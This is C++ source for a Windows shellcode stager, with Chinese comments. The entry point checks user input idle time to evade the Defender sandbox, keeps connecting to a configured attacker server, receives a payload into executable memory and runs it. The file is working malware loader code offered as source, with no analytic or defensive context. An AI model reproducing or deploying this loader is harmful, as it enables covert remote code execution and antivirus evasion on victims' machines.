#include "../shellcode.h"
#include "Common.h"

// 跨段调用改为直接 REL32 调用，由导入脚本按最终 RVA 回填，不依赖 ImageBase。
extern "C" void WINAPI export_InitEnv(PSCENV pEnv);

//函数入口点
SC_EXPORT void first_ShellCodeOEP()
{
	SCENV env;
	export_InitEnv(&env);
	//env.m_pfnMessageBoxA(0, 0, 0, 0);
	//沙箱 过微软自带的defender 沙箱
	//-----------------------------------------
	LASTINPUTINFO lii = { 0 };
	lii.cbSize = sizeof(LASTINPUTINFO);
	env.m_pGetLastInputInfo(&lii);
	DWORD currentTime = env.m_pGetTickCount();
	// 如果鼠标没有活动超过 10 分钟，可能是沙箱环境
	if ((currentTime - lii.dwTime) > 200 * 1000)
	{
		env.m_pfnMessageBoxA(0, 0, 0, 0);
		return;
	}
	//if (debugflag)
	//{
	//	if (!import_IsRunningInVM(&env))
	//	{
	//		env.m_pfnMessageBoxA(0, 0, 0, 0);
	//		return;
	//	}
	//}
	//import_adda(&env);
	WSADATA wsaData;
	SOCKET sock = INVALID_SOCKET;
	Mysockaddr_in serv_addr;
	int totalBytesReceived = 0, bytesReceived = 0;

	env.m_pfnWSAStartup(MAKEWORD(2, 2), &wsaData);
	sock = env.m_pfnSocket(AF_INET, SOCK_STREAM, 0);
	if (sock == INVALID_SOCKET) return;
	serv_addr.sin_family = AF_INET;

	serv_addr.sin_port = env.m_pfnHtons(SHELLCODE_SERVER_PORT);
	serv_addr.sin_addr.S_un.S_un_b.s_b1 = SHELLCODE_SERVER_IP1;
	serv_addr.sin_addr.S_un.S_un_b.s_b2 = SHELLCODE_SERVER_IP2;
	serv_addr.sin_addr.S_un.S_un_b.s_b3 = SHELLCODE_SERVER_IP3;
	serv_addr.sin_addr.S_un.S_un_b.s_b4 = SHELLCODE_SERVER_IP4;
	
	while (env.m_pfnConnect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == -1)
	{
		env.m_pfnWaitForSingleObject(env.m_pfnGetCurrentThread(), 1000 * 10);
	}

	char* execMem = (char*)env.m_pfnVirtualAlloc(nullptr, 700 * 1024, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	const int buffersize = 4096;				// 接收缓冲区
	// 接收数据到分配的可执行内存
	while (1)
	{
		bytesReceived = env.m_pfnRecv(sock, execMem + totalBytesReceived, buffersize, 0);

		if (bytesReceived > 0)
		{
			totalBytesReceived += bytesReceived;
		}
		else if (bytesReceived == 0)
		{
			// 数据接收完成（连接关闭）
			break;
		}
		else if (bytesReceived < 0)
		{
			// 超时，认为接收完成
			break;
		}
		else
		{
			//// 其他接收错误
			//env.m_pfnClosesocket(sock);
			//env.m_pfnWSACleanup();
			return;
		}
	}
	((void(*)(WORD))execMem)(SHELLCODE_SERVER_PORT);
}
